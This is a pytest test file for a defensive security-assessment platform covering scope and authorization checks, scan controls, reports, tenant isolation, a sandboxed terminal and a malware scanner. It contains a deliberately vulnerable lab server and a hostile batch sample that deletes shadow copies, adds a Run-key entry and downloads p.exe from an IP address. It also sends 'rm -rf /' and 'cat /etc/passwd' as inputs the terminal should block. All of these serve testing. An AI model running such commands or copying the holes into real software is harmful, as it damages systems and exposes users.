"""Cyber Command: scope enforcement, real assessments against a deliberately insecure local web server,
controls (pause / resume / cancel / emergency stop), static file analysis, toolkit, terminal sandbox, academy,
reports and tenant isolation."""
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

import pytest

from app.cyber import analysis, scope
from app.models import User
from conftest import make_user, wait_for


class InsecureHandler(BaseHTTPRequestHandler):
    """A tiny lab app with known weaknesses: no security headers, version disclosure, an exposed .git,
    a cookie without flags, reflected input and a SQL error on a quote."""

    def log_message(self, *args):
        pass

    def do_GET(self):  # noqa: N802
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path == "/.git/HEAD":
            return self._send(200, "ref: refs/heads/main\n", "text/plain")
        if u.path == "/search":
            term = q.get("q", [""])[0]
            return self._send(200, f"<html><body>Results for {term}</body></html>")
        if u.path == "/item":
            if "'" in q.get("id", [""])[0]:
                return self._send(500, "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server")
            return self._send(200, "<html>item</html>")
        if u.path == "/":
            return self._send(200, "<html><head><meta name='generator' content='LabCMS 1.2'></head>home</html>",
                              cookie="sessionid=abc123def456; Path=/")
        return self._send(404, "not found", "text/plain")

    def _send(self, code, body, ctype="text/html", cookie=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Server", "LabServer/2.4.1")
        self.send_header("X-Powered-By", "PHP/7.2.1")
        origin = self.headers.get("Origin")
        if origin:
            self.send_header("Access-Control-Allow-Origin", origin)
            self.send_header("Access-Control-Allow-Credentials", "true")
        if cookie:
            self.send_header("Set-Cookie", cookie)
        data = body.encode()
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


@pytest.fixture(scope="module")
def lab_server():
    srv = ThreadingHTTPServer(("127.0.0.1", 0), InsecureHandler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    yield srv.server_address[1]
    srv.shutdown()


def _admin(db, u):
    db.get(User, u["user"]["id"]).role = "admin"
    db.commit()


def _loopback_target(client, u, intensity="deep"):
    r = client.post("/api/cyber/targets", headers=u["headers"],
                    json={"name": "Local lab", "owner": "Me", "hosts": ["127.0.0.1"], "max_intensity": intensity})
    assert r.status_code == 201, r.text
    return r.json()


def _wait(client, u, aid, timeout=60):
    def done():
        a = client.get(f"/api/cyber/assessments/{aid}", headers=u["headers"]).json()
        return a if a["status"] not in ("queued", "running", "paused") else None
    return wait_for(done, timeout=timeout, interval=0.2)


# ------------------------------------------------------------------ scope
def test_scope_normalisation_and_membership():
    assert scope.normalize_host("https://Example.COM/path") == "example.com"
    assert scope.normalize_host("10.0.0.5") == "10.0.0.5"
    assert scope.normalize_host("192.168.1.9/24") == "192.168.1.0/24"
    with pytest.raises(scope.ScopeError):
        scope.normalize_host("10.0.0.0/16")  # more than 256 addresses
    with pytest.raises(scope.ScopeError):
        scope.normalize_host("not a host!")
    assert scope.classify("127.0.0.1") == "loopback"
    assert scope.classify("192.168.1.0/24") == "private"
    assert scope.classify("8.8.8.8") == "public"
    assert scope.host_in_scope("192.168.1.77", ["192.168.1.0/24"])
    assert not scope.host_in_scope("192.168.2.1", ["192.168.1.0/24"])
    with pytest.raises(scope.ScopeError):
        scope.resolve_in_scope("127.0.0.2", ["127.0.0.1"], "loopback")


def test_target_kinds_and_admin_approval(client, db):
    u = make_user(client)
    db.get(User, u["user"]["id"]).role = "user"  # the very first account becomes admin; this one must not be
    db.commit()
    t = _loopback_target(client, u)
    assert t["status"] == "approved" and t["kind"] == "loopback" and t["active"]

    r = client.post("/api/cyber/targets", headers=u["headers"],
                    json={"name": "Office LAN", "owner": "Acme", "hosts": ["192.168.50.0/28"]})
    assert r.status_code == 422  # a private network needs a written authorization statement
    r = client.post("/api/cyber/targets", headers=u["headers"],
                    json={"name": "Office LAN", "owner": "Acme", "hosts": ["192.168.50.0/28"],
                          "attestation": "I am the network administrator of Acme; test approved by the CTO on 1 Dec."})
    lan = r.json()
    assert lan["status"] == "pending_approval"
    assert client.post(f"/api/cyber/targets/{lan['id']}/decision", headers=u["headers"], json={}).status_code == 403

    r = client.post("/api/cyber/targets", headers=u["headers"],
                    json={"name": "Site", "owner": "Me", "hosts": ["8.8.8.8"]})
    pub = r.json()
    assert pub["status"] == "pending_verification" and pub["verify_token"].startswith("aamir-ai-verify=")
    assert client.post("/api/cyber/assessments", headers=u["headers"],
                       json={"kind": "ports", "host": "8.8.8.8", "confirm_authorized": True}).status_code == 422

    admin = make_user(client)
    _admin(db, admin)
    pending = client.get("/api/cyber/targets", headers=admin["headers"]).json()["pending_approval"]
    assert any(p["id"] == lan["id"] for p in pending)
    r = client.post(f"/api/cyber/targets/{lan['id']}/decision", headers=admin["headers"], json={"approve": True})
    assert r.json()["status"] == "approved" and r.json()["approved_by"] == admin["email"]


def test_out_of_scope_and_unconfirmed_requests_are_refused(client):
    u = make_user(client)
    _loopback_target(client, u)
    base = {"kind": "ports", "host": "127.0.0.1", "intensity": "light"}
    assert client.post("/api/cyber/assessments", headers=u["headers"], json=base).status_code == 422  # not confirmed
    r = client.post("/api/cyber/assessments", headers=u["headers"],
                    json={**base, "host": "10.1.2.3", "confirm_authorized": True})
    assert r.status_code == 422 and "approved target" in r.json()["detail"]
    r = client.post("/api/cyber/assessments", headers=u["headers"],
                    json={**base, "params": {"url": "http://evil.example/"}, "confirm_authorized": True})
    assert r.status_code == 422


# ------------------------------------------------------------------ real assessments
def test_full_assessment_finds_real_weaknesses(client, lab_server):
    u = make_user(client)
    _loopback_target(client, u)
    r = client.post("/api/cyber/assessments", headers=u["headers"], json={
        "kind": "full", "host": "127.0.0.1", "intensity": "deep", "time_limit": 120, "confirm_authorized": True,
        "params": {"ports": [lab_server, 1], "url": f"http://127.0.0.1:{lab_server}/search?q=x"}})
    assert r.status_code == 201, r.text
    a = _wait(client, u, r.json()["id"])
    assert a["status"] == "completed", a
    assert a["progress"] == 100
    titles = {f["title"] for f in a["findings"]}
    by_title = {f["title"]: f for f in a["findings"]}
    assert any(t.startswith("1 open TCP port") for t in titles)
    assert "Missing Content-Security-Policy" in titles
    assert "Clickjacking protection missing" in titles
    assert "Git repository exposed" in titles
    assert by_title["Git repository exposed"]["severity"] == "critical"
    assert "ref: refs/heads/main" in by_title["Git repository exposed"]["evidence"]
    assert any("CORS reflects arbitrary origins" in t for t in titles)
    assert any(t.startswith("Cookie 'sessionid'") for t in titles)
    leaks = [f["title"] + ": " + f["evidence"] for f in a["findings"] if "abc123def456" in str(f)]
    assert not leaks, [ln for x in leaks for ln in x.splitlines() if "abc123" in ln]  # session values are masked in evidence
    assert any("version disclosed" in t for t in titles)
    assert any("Reflected input" in t for t in titles)
    assert a["risk_score"] > 0 and a["tools_used"]
    for f in a["findings"]:
        assert f["evidence"] and f["confidence"] in ("high", "medium", "low")


def test_sql_error_detection_and_reports(client, lab_server):
    u = make_user(client)
    _loopback_target(client, u)
    r = client.post("/api/cyber/assessments", headers=u["headers"], json={
        "kind": "web", "host": "127.0.0.1", "intensity": "normal", "time_limit": 120, "confirm_authorized": True,
        "params": {"url": f"http://127.0.0.1:{lab_server}/item?id=1"}})
    a = _wait(client, u, r.json()["id"])
    sqli = [f for f in a["findings"] if f["check"] == "sqli"]
    assert sqli and sqli[0]["severity"] == "high" and "SQL syntax" in sqli[0]["evidence"]
    assert any(t["id"] == "T1190" for t in sqli[0]["attack"])

    html = client.get(f"/api/cyber/reports/{a['id']}?format=html", headers=u["headers"])
    assert html.status_code == 200 and "Executive summary" in html.text and "Scope and authorization" in html.text
    csv = client.get(f"/api/cyber/reports/{a['id']}?format=csv", headers=u["headers"])
    assert csv.text.startswith("severity,confidence,title") and "Database error" in csv.text
    rep = client.get(f"/api/cyber/reports/{a['id']}", headers=u["headers"]).json()
    assert rep["scope"][0]["authorization"] == "loopback" and rep["findings"]

    other = make_user(client)  # tenant isolation
    assert client.get(f"/api/cyber/assessments/{a['id']}", headers=other["headers"]).status_code == 404
    assert client.get(f"/api/cyber/reports/{a['id']}", headers=other["headers"]).status_code == 404


def test_pause_resume_cancel_retry_and_emergency(client):
    u = make_user(client)
    _loopback_target(client, u)
    body = {"kind": "ports", "host": "127.0.0.1", "intensity": "light", "time_limit": 120, "confirm_authorized": True,
            "params": {"ports": list(range(40000, 40600))}}
    aid = client.post("/api/cyber/assessments", headers=u["headers"], json=body).json()["id"]
    wait_for(lambda: client.get(f"/api/cyber/assessments/{aid}", headers=u["headers"]).json()["status"] == "running",
             timeout=20)
    assert client.post(f"/api/cyber/assessments/{aid}/pause", headers=u["headers"]).status_code == 200
    assert client.get(f"/api/cyber/assessments/{aid}", headers=u["headers"]).json()["status"] == "paused"
    assert client.post(f"/api/cyber/assessments/{aid}/resume", headers=u["headers"]).status_code == 200
    assert client.post(f"/api/cyber/assessments/{aid}/cancel", headers=u["headers"]).status_code == 200
    a = _wait(client, u, aid)
    assert a["status"] in ("cancelled", "completed")
    r = client.post(f"/api/cyber/assessments/{aid}/retry", headers=u["headers"])
    assert r.status_code == 200 and r.json()["retest_of"] == aid
    halted = client.post("/api/cyber/emergency-stop", headers=u["headers"], json={}).json()["halted"]
    assert halted >= 0
    _wait(client, u, r.json()["id"])
    is_admin = client.get("/api/auth/me", headers=u["headers"]).json().get("role") in ("admin", "super_admin")
    assert client.post("/api/cyber/emergency-stop", headers=u["headers"], json={"everyone": True}).status_code == (
        200 if is_admin else 403)


# ------------------------------------------------------------------ files, toolkit, terminal, academy
def test_static_malware_analysis_never_executes(client):
    u = make_user(client)
    sample = (b"@echo off\r\npowershell.exe -nop -enc SQBFAFgA\r\nvssadmin delete shadows /all /quiet\r\n"
              b"reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x\r\ncurl http://203.0.113.9/p.exe\r\n")
    r = client.post("/api/cyber/assessments/upload", headers=u["headers"], data={"kind": "malware"},
                    files={"file": ("invoice.pdf.bat", sample, "application/octet-stream")})
    assert r.status_code == 201, r.text
    a = _wait(client, u, r.json()["id"])
    titles = {f["title"] for f in a["findings"]}
    assert "Deletes backups / shadow copies (ransomware behaviour)" in titles
    assert "Encoded PowerShell command" in titles
    assert "Double file extension" in titles
    attack = next(f for f in a["findings"] if f["check"] == "attack")
    assert "T1490" in attack["evidence"]
    ioc = next(f for f in a["findings"] if f["title"] == "Indicators extracted from the file")
    assert "203.0.113.9" in ioc["evidence"]


def test_toolkit_endpoints(client):
    h = make_user(client)["headers"]
    weak = client.post("/api/cyber/toolkit/password", headers=h, json={"text": "Password1"}).json()
    strong = client.post("/api/cyber/toolkit/password", headers=h, json={"text": "correct-horse-battery-staple-91"}).json()
    assert weak["score"] < strong["score"] and "common" in " ".join(weak["problems"]).lower()
    assert client.post("/api/cyber/toolkit/hash", headers=h,
                       json={"text": "5f4dcc3b5aa765d61d8327deb882cf99"}).json()["candidates"][0]["type"].startswith("MD5")
    phish = ('From: "PayPal" <alert@paypa1.top>\nReply-To: x@other.ru\nAuthentication-Results: mx; spf=fail; dmarc=fail\n'
             'Subject: Urgent\nContent-Type: text/html\n\n'
             '<a href="http://198.51.100.3/login">https://paypal.com</a> verify your account immediately')
    p = client.post("/api/cyber/toolkit/phishing", headers=h, json={"text": phish}).json()
    assert p["summary"]["verdict"] == "likely phishing"
    logs = "\n".join(f"sshd[1]: Failed password for root from 198.51.100.7 port {i} ssh2" for i in range(12))
    lg = client.post("/api/cyber/toolkit/logs", headers=h, json={"text": logs}).json()
    assert lg["findings"][0]["severity"] == "high" and "198.51.100.7" in lg["findings"][0]["evidence"]
    assert client.post("/api/cyber/toolkit/encode", headers=h, json={"text": "aGk=", "mode": "b64d"}).json()["output"] == "hi"


def test_terminal_is_sandboxed(client):
    u = make_user(client)
    term = lambda line: client.post("/api/cyber/terminal", headers=u["headers"], json={"line": line}).json()  # noqa: E731
    assert "Built-in commands" in term("help")["output"]
    bad = term("rm -rf /")
    assert not bad["ok"] and "sandboxed" in bad["output"]
    assert not term("cat /etc/passwd")["ok"]
    assert "not inside any approved target" in term("dns 127.0.0.1")["output"]
    _loopback_target(client, u)
    assert "127.0.0.1" in term("dns 127.0.0.1")["output"]
    assert term("b64 decode aGVsbG8=")["output"] == "hello"
    assert "sunshine" in term("crack-md5 0571749e2ac330a7455809c6b0e7af90")["output"]
    assert "T1490" in term("attack T1490")["output"]
    assert "not allowed" in term("nmap --script vuln 127.0.0.1")["output"] or "not installed" in term("nmap -sT 127.0.0.1")["output"]


def test_academy_ctf_flags_stay_server_side(client):
    h = make_user(client)["headers"]
    data = client.get("/api/cyber/academy", headers=h).json()
    assert data["ctf"] and all("flag" not in c for c in data["ctf"])
    assert client.post("/api/cyber/academy/ctf/b64", headers=h, json={"answer": "nope"}).json()["correct"] is False
    ok = client.post("/api/cyber/academy/ctf/b64", headers=h, json={"answer": "flag{encoding_is_not_encryption}"}).json()
    assert ok["correct"] and ok["points"] == 50
    done = client.post("/api/cyber/academy/lessons/owasp/complete", headers=h).json()
    assert done["points"] == 60


def test_assistant_plans_actions(client):
    u = make_user(client)
    r = client.post("/api/cyber/assistant", headers=u["headers"], json={"text": "Check the TLS of 127.0.0.1"}).json()
    assert r["intent"] == "tls" and "Which target" in r["reply"] or "approved" in r["reply"].lower()
    _loopback_target(client, u)
    r = client.post("/api/cyber/assistant", headers=u["headers"], json={"text": "check the ports on 127.0.0.1"}).json()
    assert r["intent"] == "ports" and r.get("assessment")
    stop = client.post("/api/cyber/assistant", headers=u["headers"], json={"text": "stop all scans"}).json()
    assert stop["intent"] == "stop_all"
    _wait(client, u, r["assessment"])
    expl = client.post("/api/cyber/assistant", headers=u["headers"], json={"text": "explain the OWASP top 10"}).json()
    assert expl["intent"] == "explain" and expl["reply"]


def test_overview_tools_monitor(client):
    u = make_user(client)
    ov = client.get("/api/cyber/overview", headers=u["headers"]).json()
    assert set(ov["counts"]) == {"critical", "high", "medium", "low", "info"} and ov["posture"] is None
    tools = client.get("/api/cyber/tools", headers=u["headers"]).json()["tools"]
    assert len(tools) > 30 and all(t["status"] in ("installed", "not installed", "python module") for t in tools)
    for t in tools:  # never pretend: installed means a real path (or an importable module)
        assert (t["status"] == "installed") == bool(t["path"])
    mon = client.get("/api/cyber/monitor", headers=u["headers"]).json()
    assert 0 <= mon["health"]["cpu"] <= 100 and "auth" in mon
    cat = client.get("/api/cyber/catalog", headers=u["headers"]).json()
    assert len(cat["assessments"]) == 14 and len(cat["agents"]) == 15


def test_analysis_units():
    assert analysis.identify_hash("$2b$12$" + "a" * 53)["candidates"][0]["type"] == "bcrypt"
    found = analysis.extract_iocs("beacon to http://bad.example.xyz/x and 203.0.113.5, hash " + "a" * 64)
    assert "url" in found and "ipv4" in found and "sha256" in found and "md5" not in found
    pol = analysis.policy_audit({"min_length": 6, "mfa": False, "storage": "md5"})
    sev = {f["title"]: f["severity"] for f in pol}
    assert sev["Minimum length 6 is below 8"] == "high" and any(v == "critical" for v in sev.values())
